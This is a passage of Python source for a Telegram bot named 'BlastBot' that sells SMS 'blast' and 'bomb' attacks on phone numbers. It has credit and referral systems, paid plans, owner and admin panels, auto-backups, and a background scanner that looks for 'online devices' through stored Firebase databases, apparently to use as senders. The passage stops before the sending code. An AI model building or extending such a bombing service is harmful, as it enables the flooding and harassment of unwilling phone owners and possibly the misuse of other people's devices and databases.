import asyncio, json, os, time, logging, random, string, threading, io, re, collections
from datetime import datetime
from copy import deepcopy
from collections import defaultdict, deque

import aiohttp
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, CallbackQuery,
    InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton,
    ChatMemberUpdated,
    FSInputFile
)
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.exceptions import TelegramBadRequest

# ========== FILE LOCK FOR RACE CONDITION PROTECTION ==========
_DB_LOCK = threading.Lock()


logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s — %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("BlastBot")

# ══════════════════════════════════════════════════════════════════
# v4.0 ULTRA — PREMIUM EMOJI IDs (EXPANDED)
# ══════════════════════════════════════════════════════════════════
EMOJI_FIRE      = "5289722755871162900"
EMOJI_STAR      = "5372849966689566579"
EMOJI_ROCKET    = "5359664288241829619"
EMOJI_CROWN     = "6237927637906364256"
EMOJI_SHIELD    = "6235476345451716705"
EMOJI_MONEY     = "6244678063775289843"
EMOJI_PHONE     = "6239930832128056797"
EMOJI_CHECK     = "4958689671950369798"
EMOJI_CROSS     = "4958900559139570572"
EMOJI_WARNING   = "4958526153955476488"
EMOJI_LOCK      = "4956719506027185156"
EMOJI_GIFT      = "5084613633418199991"
EMOJI_BELL      = "5098265504796115765"
EMOJI_GEAR      = "5116414868357907335"
EMOJI_VIDEO     = "5372849966689566579"
EMOJI_BOMB      = "5188311971086546598"
EMOJI_CRYSTAL   = "5361824055745785234"
EMOJI_DIAMOND   = "5368324170671202286"
EMOJI_LIGHTNING = "5287827609048386316"
EMOJI_WAVE      = "5307948792898992019"
EMOJI_COIN      = "5282729046048238120"
EMOJI_USERS     = "5307901517467364940"
EMOJI_CHART     = "5309852064399478830"
EMOJI_CAMERA    = "5301117628831493525"

FIRE_EFFECT_ID = "5104841245755180586"

# ══════════════════════════════════════════════════════════════════
# FONT MAPS
# ══════════════════════════════════════════════════════════════════
SMALL_CAPS_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
    "ᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢ0123456789"
)
BOLD_MAP = str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
    "𝗔𝗕𝗖𝗗𝗘𝗙𝗚𝗛𝗜𝗝𝗞𝗟𝗠𝗡𝗢𝗣𝗤𝗥𝗦𝗧𝗨𝗩𝗪𝗫𝗬𝗭𝗮𝗯𝗰𝗱𝗲𝗳𝗴𝗵𝗶𝗷𝗸𝗹𝗺𝗻𝗼𝗽𝗾𝗿𝘀𝘁𝘂𝘃𝘄𝘅𝘆𝘇𝟬𝟭𝟮𝟯𝟰𝟱𝟲𝟳𝟴𝟵"
)

def sc(text: str) -> str:
    return text.translate(SMALL_CAPS_MAP)

def bf(text: str) -> str:
    """Unicode bold font — panel titles."""
    return text.translate(BOLD_MAP)

def em(emoji_id: str, fallback: str = "⭐") -> str:
    if emoji_id:
        return f'<tg-emoji emoji-id="{emoji_id}">{fallback}</tg-emoji>'
    return fallback

# ══════════════════════════════════════════════════════════════════
# QUOTE FORMAT — ALL BOT REPLIES IN BLOCKQUOTE
# ══════════════════════════════════════════════════════════════════
SEP      = "━━━━━━━━━━━━━━━━━━"
SEP_THIN = "─────────────────"

def Q(text: str, expandable: bool = False) -> str:
    """Wrap in Telegram <blockquote> — use on ALL bot reply texts."""
    tag = "blockquote expandable" if expandable else "blockquote"
    return f"<{tag}>{text}</{tag.split()[0]}>"

def Qx(text: str) -> str:
    """Expandable blockquote for long panel texts."""
    return Q(text, expandable=True)

def err(text: str) -> str:
    return Q(f"{em(EMOJI_CROSS,'❌')} {sc(text)}")

def ok_msg(text: str) -> str:
    return Q(f"{em(EMOJI_CHECK,'✅')} {sc(text)}")

def warn_msg(text: str) -> str:
    return Q(f"{em(EMOJI_WARNING,'⚠️')} {sc(text)}")

def info_msg(text: str) -> str:
    return Q(f"{em(EMOJI_STAR,'ℹ️')} {sc(text)}")

# ══════════════════════════════════════════════════════════════════
# BUTTON BUILDERS — TG Color API
# style="primary"=blue | "success"=green | "danger"=red
# ══════════════════════════════════════════════════════════════════
def btn(text: str, callback_data: str, emoji_id: str = None,
        fallback_emoji: str = "", style: str = None,
        sc_text: bool = True) -> InlineKeyboardButton:
    label = sc(text) if sc_text else text
    if fallback_emoji and not emoji_id:
        label = f"{fallback_emoji} {label}".strip()
    kwargs = {"text": label, "callback_data": callback_data}
    if emoji_id:
        kwargs["icon_custom_emoji_id"] = emoji_id
    if style in ("primary", "success", "danger"):
        kwargs["style"] = style
    return InlineKeyboardButton(**kwargs)

def btn_url(text: str, url: str, emoji_id: str = None,
            fallback_emoji: str = "", style: str = None,
            sc_text: bool = True) -> InlineKeyboardButton:
    label = sc(text) if sc_text else text
    if fallback_emoji and not emoji_id:
        label = f"{fallback_emoji} {label}".strip()
    kwargs = {"text": label, "url": url}
    if emoji_id:
        kwargs["icon_custom_emoji_id"] = emoji_id
    if style in ("primary", "success", "danger"):
        kwargs["style"] = style
    return InlineKeyboardButton(**kwargs)

def style_btn(text: str, style: str = "primary",
              request_contact: bool = False,
              request_location: bool = False) -> KeyboardButton:
    return KeyboardButton(
        text=sc(text),
        style=style if style in ("primary", "success", "danger") else None,
        request_contact=request_contact,
        request_location=request_location,
    )

# ══════════════════════════════════════════════════════════════════
# REPLY KEYBOARD — Redesigned v4.0
# ══════════════════════════════════════════════════════════════════
def default_reply_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [style_btn("📤 SMS Blast", style="success"),
             style_btn("💣 Bomb",      style="danger")],
            [style_btn("💰 Credits",   style="primary"),
             style_btn("🎁 Redeem",    style="primary")],
            [style_btn("📊 Stats",     style="primary"),
             style_btn("👥 Refer",     style="primary")],
            [style_btn("🛑 Stop Blast",style="danger"),
             style_btn("ℹ️ Info",      style="primary")],
        ],
        resize_keyboard=True,
    )

def owner_reply_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [style_btn("👑 Owner Panel",style="danger"),
             style_btn("📤 SMS Blast",  style="success")],
            [style_btn("💣 Bomb Panel", style="danger"),
             style_btn("📢 Broadcast",  style="primary")],
            [style_btn("🛑 Stop Blast", style="danger"),
             style_btn("⚙️ Settings",   style="primary")],
        ],
        resize_keyboard=True,
    )

MAIN_OWNER = 8695946179
SUPER_ADMIN_NAME = "@sahilxalone"
SUPER_ADMIN_LINK = "https://t.me/sahilxalone"
SUPER_ADMINS = [8695946179]

BOT_TOKEN = ""
LOG_CHANNEL_ID = -1003978116236

_DATA_FILE = "bla1st_data.json"
_VERSION = "v4.1-ULTRA"
BOT_START_TIME = time.time()
_PROGRESS_UPDATE_INTERVAL = 1.0
_SEND_DELAY = 0.3
_BACKGROUND_SCAN_INTERVAL = 60.0

SPEED_FAST = 0.05
SPEED_MEDIUM = 0.2
SPEED_SLOW = 0.5
SPEED_DEFAULT = SPEED_MEDIUM

async def send_fire_effect_private(bot: Bot, chat_id: int):
    try:
        async with aiohttp.ClientSession() as session:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            payload = {"chat_id": chat_id, "text": "🔥", "message_effect_id": FIRE_EFFECT_ID}
            async with session.post(url, json=payload, timeout=5) as resp:
                res = await resp.json()
                if res.get("ok"):
                    msg_id = res["result"]["message_id"]
                    await asyncio.sleep(2)
                    del_url = f"https://api.telegram.org/bot{BOT_TOKEN}/deleteMessage"
                    await session.post(del_url, json={"chat_id": chat_id, "message_id": msg_id})
    except Exception as e:
        log.warning(f"Fire Effect Trigger Failed: {e}")

async def send_channel_log(bot: Bot, text: str):
    """Auto-wraps log text in blockquote for consistent GC formatting."""
    try:
        quoted = Q(text) if not text.startswith("<blockquote") else text
        await bot.send_message(LOG_CHANNEL_ID, quoted, parse_mode="HTML")
    except Exception as e:
        log.error(f"Failed to send channel log: {e}")

# ══════════════════════════════════════════════════════════════════
# AUTO BACKUP MANAGER v4.0
# ══════════════════════════════════════════════════════════════════
_BACKUP_INTERVALS = {
    "30m":  1800,
    "1h":   3600,
    "3h":   10800,
    "6h":   21600,
    "12h":  43200,
    "24h":  86400,
}
_DEFAULT_BACKUP_INTERVAL = "1h"
_backup_count   = 0
_last_backup_ts = 0

async def _do_backup(bot: Bot) -> bool:
    """Execute one backup — returns True on success."""
    global _backup_count, _last_backup_ts
    if not os.path.exists(_DATA_FILE):
        return False
    try:
        d        = load()
        users    = len(d.get("users", {}))
        fbs      = len(d.get("firebases", []))
        total_s  = d.get("stats", {}).get("total_sent", 0)
        filesize = os.path.getsize(_DATA_FILE)
        size_kb  = round(filesize / 1024, 1)
        _backup_count += 1
        _last_backup_ts = int(time.time())

        caption = Q(
            f"📦 <b>{bf('AUTO BACKUP')}</b> #{_backup_count}\n"
            f"{SEP_THIN}\n"
            f"📅 ᴛɪᴍᴇ      : <code>{datetime.now().strftime('%d/%m/%Y %H:%M:%S')}</code>\n"
            f"📂 ғɪʟᴇ      : <code>{_DATA_FILE}</code>\n"
            f"💾 sɪᴢᴇ      : <b>{size_kb} KB</b>\n"
            f"{SEP_THIN}\n"
            f"👥 ᴜsᴇʀs     : <b>{users}</b>\n"
            f"🔥 ғɪʀᴇʙᴀsᴇs : <b>{fbs}</b>\n"
            f"📤 ᴛᴏᴛᴀʟ sᴇɴᴛ: <b>{total_s}</b>\n"
            f"{SEP_THIN}\n"
            f"<i>ʙᴀᴄᴋᴜᴘ #{_backup_count} — ᴀᴜᴛᴏ</i>"
        )
        await bot.send_document(
            chat_id=LOG_CHANNEL_ID,
            document=FSInputFile(_DATA_FILE),
            caption=caption,
            parse_mode="HTML"
        )
        log.info(f"[BACKUP] #{_backup_count} sent — {size_kb}KB — {users} users")
        return True
    except Exception as e:
        log.error(f"[BACKUP] Failed: {e}")
        return False

async def background_backup_sender(bot: Bot):
    """
    Auto backup loop.
    Interval read from data["settings"]["backup_interval"] every cycle.
    Default: 1h. Supported: 30m / 1h / 3h / 6h / 12h / 24h
    """
    log.info("[BACKUP] Auto backup manager STARTED")
    while True:
        try:
            d        = load()
            interval_key = d.get("settings", {}).get(
                "backup_interval", _DEFAULT_BACKUP_INTERVAL
            )
            interval = _BACKUP_INTERVALS.get(interval_key, 3600)
        except Exception:
            interval = 3600

        await asyncio.sleep(interval)
        await _do_backup(bot)

class UserSession:
    __slots__ = ['uid', 'cancelled', 'sent', 'failed', 'task', 'start_time', 'lock', 'number', 'target_uid', 'blast_data']

    def __init__(self, uid: int):
        self.uid = uid
        self.cancelled = False
        self.sent = 0
        self.failed = 0
        self.task = None
        self.start_time = time.time()
        self.lock = asyncio.Lock()
        self.number = None
        self.target_uid = None
        self.blast_data = None

USER_SESSIONS = {}
SESSIONS_LOCK = asyncio.Lock()
CACHED_DEVICES = []
LAST_SCAN_TIME = 0
SCANNING_IN_PROGRESS = False
SCAN_STATUS = f"{em(EMOJI_WARNING, '⏳')} ɴᴏᴛ sᴛᴀʀᴛᴇᴅ"
DEVICE_HEALTH_LOG = []
FB_DEVICE_COUNTS = {}
SCAN_LOCK = asyncio.Lock()
PROTECTED_NUMBERS = {}

class S(StatesGroup):
    send_number = State()
    send_message = State()
    send_speed = State()
    send_count = State()
    owner_send_number = State()
    owner_send_message = State()
    owner_send_speed = State()
    owner_send_count = State()
    admin_send_number = State()
    admin_send_message = State()
    admin_send_speed = State()
    admin_send_count = State()
    redeem_code = State()
    add_firebase = State()
    add_firebase_file = State()
    add_owner = State()
    add_admin = State()
    ban_user = State()
    unban_user = State()
    broadcast = State()
    fj_add_channel = State()
    fj_add_link = State()
    add_plan_name = State()
    add_plan_price = State()
    add_plan_credits = State()
    add_plan_link = State()
    add_credits_uid = State()
    add_credits_amount = State()
    deduct_credits_uid = State()
    deduct_credits_amount = State()
    gen_redeem_credits = State()
    gen_redeem_uses = State()
    set_ref_credits = State()
    protect_number = State()
    track_number = State()
    transfer_credits_uid = State()
    transfer_credits_amount = State()
    add_all_credits_amount = State()
    deduct_all_credits_amount = State()
    add_video = State()
    add_media_spoiler_confirm = State()
    # ── Media Manager v4 ──
    media_add         = State()
    media_set_caption = State()
    media_welcome_text = State()
    # ── Bomb ──
    bomb_number = State()
    bomb_mode   = State()
    bomb_rounds = State()
    # ── Ban with reason ──
    ban_target  = State()
    ban_reason  = State()
    # ── Admin note ──
    admin_note  = State()
    # ── v4.1 High Impact ──
    multi_csv_upload      = State()
    multi_message         = State()
    multi_speed           = State()
    multi_count           = State()
    template_add_name     = State()
    template_add_body     = State()
    contact_add_name      = State()
    contact_add_number    = State()
    user_search           = State()
    maintenance_msg       = State()
    owner_2fa_pin         = State()
    broadcast_buttons     = State()

def _default_data() -> dict:
    return {
        "owners": [MAIN_OWNER],
        "admins": [],
        "banned": [],
        "free_mode": False,
        "approved": [],
        "firebases": [],
        "users": {},
        "stats": {
            "total_sent": 0,
            "total_failed": 0,
            "total_bombs": 0,
            "total_bomb_hits": 0,
            "total_bomb_failed": 0,
            "api_usage": {}
        },
        "premium": {"ref_credits": 3},
        "force_join": {"enabled": False, "channels": []},
        "pricing": {"plans": []},
        "redeem_codes": {},
        "settings": {
            "ref_credits": 3,
            "max_owners": 6,
            "auto_ban_threshold": 12,
            "auto_ban_window": 30,
            "backup_interval": "1h",
        },
        "sms_history": {},
        "activity_log": [],
        "protected_numbers": {},
        "videos": [],
        "bomb_history": {},
        "scheduled_blasts": {},
        "user_notes": {},
        "ban_reasons": {},
        "welcome_config": {
            "caption_template": "ᴡᴇʟᴄᴏᴍᴇ {name}!\nᴛᴜᴍʜᴀʀᴇ ᴘᴀss <b>{credits}</b> ᴄʀᴇᴅɪᴛs ʜᴀɪɴ 🚀\nɴɪᴄʜᴇ sᴇ sʜᴜʀᴜ ᴋᴀʀᴏ:",
            "welcome_slot": 0,
            "show_media": True,
        },
        "maintenance": {"enabled": False, "message": "🛠 Bot under maintenance. Try again later."},
        "sms_templates": [],
        "contact_lists": {},
        "owner_pin": "",
        "daily_stats": {"last_report": 0},
    }

def load() -> dict:
    with _DB_LOCK:
        if os.path.exists(_DATA_FILE):
            try:
                with open(_DATA_FILE, "r", encoding="utf-8") as f:
                    data = json.load(f)
                default = _default_data()
                for k, v in default.items():
                    if k not in data:
                        data[k] = v
                if MAIN_OWNER not in data.get("owners", []):
                    data["owners"].insert(0, MAIN_OWNER)
                for uid_str, u in data.get("users", {}).items():
                    if "credits" not in u:
                        u["credits"] = 0
                    if "sms_history" not in u:
                        u["sms_history"] = []
                    if "manual_added_credits" not in u:
                        u["manual_added_credits"] = 0
                # Load protected numbers from disk into global
                global PROTECTED_NUMBERS
                PROTECTED_NUMBERS = data.get("protected_numbers", {})
                return data
            except Exception as e:
                log.error(f"Load error: {e}")
        d = _default_data()
        save(d)
        return d

def save(d: dict):
    with _DB_LOCK:
        # Sync PROTECTED_NUMBERS into data before saving
        d["protected_numbers"] = PROTECTED_NUMBERS
        with open(_DATA_FILE, "w", encoding="utf-8") as f:
            json.dump(d, f, indent=2, ensure_ascii=False)

def atomic_update(mutate_fn):
    """
    Load, mutate, save — all under a SINGLE lock hold so no other
    load()/save() pair can interleave and clobber this write.
    This fixes the 'Invalid redeem code' bug caused by lost updates
    when two handlers race between separate load() and save() calls.
    mutate_fn(d) -> returns whatever you want back to the caller.
    """
    with _DB_LOCK:
        if os.path.exists(_DATA_FILE):
            try:
                with open(_DATA_FILE, "r", encoding="utf-8") as f:
                    d = json.load(f)
            except Exception as e:
                log.error(f"atomic_update load error: {e}")
                d = _default_data()
        else:
            d = _default_data()

        default = _default_data()
        for k, v in default.items():
            if k not in d:
                d[k] = v
        if MAIN_OWNER not in d.get("owners", []):
            d["owners"].insert(0, MAIN_OWNER)
        for uid_str, u in d.get("users", {}).items():
            if "credits" not in u:
                u["credits"] = 0
            if "sms_history" not in u:
                u["sms_history"] = []
            if "manual_added_credits" not in u:
                u["manual_added_credits"] = 0

        global PROTECTED_NUMBERS
        PROTECTED_NUMBERS = d.get("protected_numbers", {})

        result = mutate_fn(d)

        d["protected_numbers"] = PROTECTED_NUMBERS
        with open(_DATA_FILE, "w", encoding="utf-8") as f:
            json.dump(d, f, indent=2, ensure_ascii=False)

        return result

def reg_user(uid: int, name: str, d: dict) -> bool:
    k = str(uid)
    if k not in d["users"]:
        d["users"][k] = {
            "name": name, "uses": 0, "credits": 0,
            "manual_added_credits": 0,
            "joined_at": int(time.time()),
            "refer_code": None, "referred_by": None,
            "sms_history": []
        }
        return True
    return False

def log_activity(d: dict, action: str, uid: int, details: str = ""):
    d.setdefault("activity_log", []).append({
        "timestamp": int(time.time()), "uid": uid, "action": action, "details": details
    })
    if len(d["activity_log"]) > 1000:
        d["activity_log"] = d["activity_log"][-1000:]

def is_main_owner(uid: int) -> bool:
    return uid == MAIN_OWNER

def is_owner(uid: int, d: dict) -> bool:
    return uid in d.get("owners", [MAIN_OWNER]) or uid in SUPER_ADMINS

def is_admin(uid: int, d: dict) -> bool:
    return is_owner(uid, d) or uid in d.get("admins", [])

def is_banned(uid: int, d: dict) -> bool:
    return uid in d.get("banned", [])

def can_use(uid: int, d: dict) -> bool:
    if is_banned(uid, d):
        return False
    if is_admin(uid, d):
        return True
    if d.get("free_mode"):
        return True
    if uid in d.get("approved", []):
        return True
    return False

def role_tag(uid: int, d: dict) -> str:
    if is_main_owner(uid): return f"{em(EMOJI_CROWN, '👑')} ᴍᴀɪɴ ᴏᴡɴᴇʀ"
    if is_owner(uid, d): return f"{em(EMOJI_CROWN, '🔱')} ᴏᴡɴᴇʀ"
    if uid in d.get("admins", []): return f"{em(EMOJI_SHIELD, '🛡')} ᴀᴅᴍɪɴ"
    if uid in d.get("approved", []): return f"{em(EMOJI_CHECK, '✅')} ᴀᴘᴘʀᴏᴠᴇᴅ"
    if d.get("free_mode"): return f"{em(EMOJI_GIFT, '🆓')} ғʀᴇᴇ ᴜsᴇʀ"
    return f"{em(EMOJI_CROSS, '❌')} ɴᴏ ᴀᴄᴄᴇss"

def get_user_credits(uid: int, d: dict) -> int:
    return d.get("users", {}).get(str(uid), {}).get("credits", 0)

def add_credits(uid: int, amount: int, d: dict, is_manual: bool = False):
    k = str(uid)
    if k not in d.get("users", {}):
        d["users"][k] = {"credits": 0, "manual_added_credits": 0}
    if "manual_added_credits" not in d["users"][k]:
        d["users"][k]["manual_added_credits"] = 0
    d["users"][k]["credits"] = d["users"][k].get("credits", 0) + amount
    if is_manual:
        d["users"][k]["manual_added_credits"] += amount

def deduct_credits(uid: int, amount: int, d: dict) -> bool:
    k = str(uid)
    if k in d.get("users", {}):
        current = d["users"][k].get("credits", 0)
        if current >= amount:
            d["users"][k]["credits"] = current - amount
            return True
    return False

def generate_user_refer_code(uid: int, d: dict) -> str:
    k = str(uid)
    if k in d.get("users", {}) and d["users"][k].get("refer_code"):
        return d["users"][k]["refer_code"]
    while True:
        code = "REF" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
        exists = any(u.get("refer_code") == code for u in d.get("users", {}).values())
        if not exists:
            break
    if k in d.get("users", {}):
        d["users"][k]["refer_code"] = code
    return code

def process_referral(new_uid: int, code: str, d: dict) -> tuple:
    referrer_uid = None
    for uid_str, udata in d.get("users", {}).items():
        if udata.get("refer_code") == code:
            referrer_uid = int(uid_str)
            break
    if not referrer_uid:
        return False, f"{em(EMOJI_CROSS, '❌')} ɪɴᴠᴀʟɪᴅ ʀᴇғᴇʀʀᴀʟ ᴄᴏᴅᴇ!", None
    if referrer_uid == new_uid:
        return False, f"{em(EMOJI_CROSS, '❌')} ᴀᴘɴᴀ ᴄᴏᴅᴇ ᴋʜᴜᴅ ᴜsᴇ ɴᴀʜɪɴ ᴋᴀʀ sᴀᴋᴛᴇ!", None
    if d["users"].get(str(new_uid), {}).get("referred_by"):
        return False, f"{em(EMOJI_CROSS, '❌')} ᴀᴀᴘ ᴘᴇʜʟᴇ sᴇ ʀᴇғᴇʀ ʜᴏ ᴄʜᴜᴋᴇ ʜᴀɪɴ!", None
    ref_credits = d.get("settings", {}).get("ref_credits", 3)
    add_credits(new_uid, ref_credits, d, is_manual=False)
    add_credits(referrer_uid, ref_credits, d, is_manual=False)
    d["users"][str(new_uid)]["referred_by"] = referrer_uid
    save(d)
    return True, f"{em(EMOJI_GIFT, '🎉')} ᴡᴇʟᴄᴏᴍE! ᴀᴀᴘᴋᴏ {ref_credits} ᴄʀᴇᴅɪᴛs ᴍɪʟᴇ ʜᴀɪɴ!", referrer_uid

async def send_random_video(bot: Bot, chat_id: int, caption: str = ""):
    """
    Sends one random media item (photo or video) from the saved media library.
    Backward compatible: old entries stored as plain file_id strings are treated
    as videos with no spoiler. New entries are dicts: {"type": "video"|"photo", "file_id": ..., "spoiler": bool}.
    """
    d = load()
    videos = d.get("videos", [])
    if not videos:
        return
    media_item = random.choice(videos)

    if isinstance(media_item, dict):
        media_type = media_item.get("type", "video")
        file_id    = media_item.get("file_id")
        spoiler    = bool(media_item.get("spoiler", False))
    else:
        media_type = "video"
        file_id    = media_item
        spoiler    = False

    if not file_id:
        return

    try:
        if media_type == "photo":
            await bot.send_photo(chat_id, photo=file_id, caption=caption, parse_mode="HTML", has_spoiler=spoiler)
        else:
            await bot.send_video(chat_id, video=file_id, caption=caption, parse_mode="HTML", has_spoiler=spoiler)
    except Exception as e:
        log.error(f"Failed to send random media: {e}")

async def send_media_with_caption(bot: Bot, chat_id: int, d: dict, text: str, markup):
    """Legacy wrapper — now wraps text in Q() then sends via send_welcome logic."""
    quoted = Q(text) if not text.startswith("<blockquote") else text
    videos = d.get("videos", [])
    visible_len = len(re.sub(r"<[^>]+>", "", quoted))
    if videos and visible_len <= 1000:
        item = random.choice(videos)
        if isinstance(item, dict):
            mtype = item.get("type", "video")
            fid   = item.get("file_id")
            spoiler = bool(item.get("spoiler", False))
        else:
            mtype, fid, spoiler = "video", item, False
        try:
            if mtype == "photo":
                await bot.send_photo(chat_id, photo=fid, caption=quoted,
                                     parse_mode="HTML", reply_markup=markup, has_spoiler=spoiler)
            else:
                await bot.send_video(chat_id, video=fid, caption=quoted,
                                     parse_mode="HTML", reply_markup=markup, has_spoiler=spoiler)
            return
        except Exception as e:
            log.error(f"Combined media send failed: {e}")
    await bot.send_message(chat_id, quoted, reply_markup=markup, parse_mode="HTML")

async def send_welcome(bot: Bot, chat_id: int, uid: int, d: dict, markup):
    """
    /start reply: picks welcome_slot media, renders caption template,
    sends as quoted blockquote caption + inline keyboard.
    Falls back to plain text message if no media.
    """
    cfg     = d.get("welcome_config", {})
    tpl     = cfg.get("caption_template",
                      "ᴡᴇʟᴄᴏᴍᴇ {name}!\nᴛᴜᴍʜᴀʀᴇ ᴘᴀss <b>{credits}</b> ᴄʀᴇᴅɪᴛs ʜᴀɪɴ 🚀")
    videos  = d.get("videos", [])
    ws      = cfg.get("welcome_slot", 0)
    show    = cfg.get("show_media", True)
    udata   = d.get("users", {}).get(str(uid), {})
    name    = udata.get("name", "User")
    creds   = get_user_credits(uid, d)

    caption_raw = (tpl
                   .replace("{name}", name)
                   .replace("{credits}", str(creds))
                   .replace("{uid}", str(uid)))
    caption = Q(caption_raw)

    item = None
    if show and videos:
        item = videos[ws] if ws < len(videos) else videos[0]

    if not item:
        await bot.send_message(chat_id, caption, parse_mode="HTML", reply_markup=markup)
        return

    mtype   = item.get("type", "video") if isinstance(item, dict) else "video"
    fid     = item.get("file_id") if isinstance(item, dict) else item
    spoiler = bool(item.get("spoiler", False)) if isinstance(item, dict) else False

    visible_len = len(re.sub(r"<[^>]+>", "", caption))
    if visible_len > 1000:
        try:
            if mtype == "photo":
                await bot.send_photo(chat_id, photo=fid, has_spoiler=spoiler)
            else:
                await bot.send_video(chat_id, video=fid, has_spoiler=spoiler)
        except Exception:
            pass
        await bot.send_message(chat_id, caption, parse_mode="HTML", reply_markup=markup)
        return
    try:
        if mtype == "photo":
            await bot.send_photo(chat_id, photo=fid, caption=caption,
                                 parse_mode="HTML", reply_markup=markup, has_spoiler=spoiler)
        else:
            await bot.send_video(chat_id, video=fid, caption=caption,
                                 parse_mode="HTML", reply_markup=markup, has_spoiler=spoiler)
    except Exception as e:
        log.error(f"send_welcome media failed: {e}")
        await bot.send_message(chat_id, caption, parse_mode="HTML", reply_markup=markup)

async def safe_edit(message, text, reply_markup=None, parse_mode="HTML", **kwargs):
    """
    Media message (photo/video caption) aur plain text message dono ko handle karta hai.
    edit_text fail ho jaye (media message pe) toh edit_caption use karta hai.
    """
    try:
        return await message.edit_text(text, reply_markup=reply_markup, parse_mode=parse_mode, **kwargs)
    except TelegramBadRequest:
        kwargs.pop("disable_web_page_preview", None)
        return await message.edit_caption(caption=text, reply_markup=reply_markup, parse_mode=parse_mode, **kwargs)

def kb(*rows) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=t, callback_data=c) for t, c in row]
        for row in rows
    ])

def speed_kb(prefix: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            btn("ғᴀsᴛ", f"{prefix}:speed:fast", EMOJI_ROCKET, "🚀", style="danger"),
            btn("ᴍᴇᴅɪᴜᴍ", f"{prefix}:speed:medium", EMOJI_STAR, "⚡", style="primary"),
            btn("sʟᴏᴡ", f"{prefix}:speed:slow", EMOJI_PHONE, "🐢", style="success")
        ],
        [btn("ᴄᴀɴᴄᴇʟ", f"{prefix}:home", EMOJI_CROSS, "❌", style="danger")]
    ])

def progress_bar(current: int, total: int, width: int = 20) -> str:
    if total <= 0:
        return "░" * width
    filled = min(width, int(width * current / total))
    return "█" * filled + "░" * (width - filled)

def progress_text(sent: int, failed: int, total: int, credits: int = None, speed_label: str = "⚡ MEDIUM") -> str:
    bar     = progress_bar(sent + failed, total)
    percent = int(((sent + failed) / total) * 100) if total > 0 else 0
    body = (
        f"{em(EMOJI_ROCKET,'⏳')} <b>{bf('SENDING...')}</b>\n"
        f"{SEP_THIN}\n"
        f"{bar}  <b>{percent}%</b>\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_CHECK,'✅')} sᴇɴᴛ     : <b>{sent}</b>\n"
        f"{em(EMOJI_CROSS,'❌')} ғᴀɪʟᴇᴅ   : <b>{failed}</b>\n"
        f"{em(EMOJI_STAR,'📊')}  ᴛᴏᴛᴀʟ   : <b>{sent+failed}</b> / <b>{total}</b>\n"
        f"{em(EMOJI_ROCKET,'⚡')} sᴘᴇᴇᴅ   : <b>{speed_label}</b>"
    )
    if credits is not None:
        body += f"\n{em(EMOJI_COIN,'💳')} ᴄʀᴇᴅɪᴛs : <b>{credits}</b>"
    body += f"\n{SEP_THIN}\n<i>🛑 sᴛᴏᴘ ʙᴜᴛᴛᴏɴ ᴅᴀʙᴀᴏ ᴀɢᴀʀ ʀᴏᴋɴᴀ ʜᴏ</i>"
    return Q(body)

def stop_send_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("sᴛᴏᴘ sᴇɴᴅɪɴɢ", "user:stop_send", EMOJI_CROSS, "🛑", style="danger")]
    ])

def mask_number(number: str) -> str:
    if len(number) <= 4:
        return number
    return number[:2] + "******" + number[-4:]

def get_scan_status() -> str:
    global SCAN_STATUS, CACHED_DEVICES, LAST_SCAN_TIME, SCANNING_IN_PROGRESS

    if SCANNING_IN_PROGRESS:
        return f"{em(EMOJI_WARNING, '⏳')} sᴄᴀɴɴɪɴɢ..."

    if not CACHED_DEVICES:
        return f"{em(EMOJI_CROSS, '🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs"

    device_count = len(CACHED_DEVICES)
    time_diff = time.time() - LAST_SCAN_TIME

    if time_diff < 60:
        return f"{em(EMOJI_CHECK, '🟢')} {device_count} ᴅᴇᴠɪᴄᴇs"
    elif time_diff < 300:
        return f"{em(EMOJI_WARNING, '🟡')} {device_count} ᴅᴇᴠɪᴄᴇs ({int(time_diff/60)}ᴍ ᴏʟᴅ)"
    else:
        return f"{em(EMOJI_CROSS, '🔴')} {device_count} ᴅᴇᴠɪᴄᴇs ({int(time_diff/60)}ᴍ ᴏʟᴅ)"

async def background_firebase_scanner(bot: Bot):
    global CACHED_DEVICES, LAST_SCAN_TIME, SCANNING_IN_PROGRESS, SCAN_STATUS, DEVICE_HEALTH_LOG

    log.info("Background Firebase Scanner STARTED")
    first_scan_done = False

    while True:
        async with SCAN_LOCK:
            if SCANNING_IN_PROGRESS:
                await asyncio.sleep(5)
                continue
            SCANNING_IN_PROGRESS = True

        SCAN_STATUS = f"{em(EMOJI_WARNING, '🔍')} sᴄᴀɴɴɪɴɢ ғɪʀᴇʙᴀsᴇ ᴀᴘɪs..."
        start_scan = time.time()

        try:
            d = load()
            fbs = d.get("firebases", [])

            if not fbs:
                SCAN_STATUS = f"{em(EMOJI_WARNING, '⚠️')} ɴᴏ ғɪʀᴇʙᴀsᴇ ᴅʙs ᴄᴏɴғɪɢᴜʀᴇᴅ"
                CACHED_DEVICES = []
                async with SCAN_LOCK:
                    SCANNING_IN_PROGRESS = False
                await asyncio.sleep(_BACKGROUND_SCAN_INTERVAL)
                continue

            devices = await get_all_online_devices(d)
            scan_duration = time.time() - start_scan

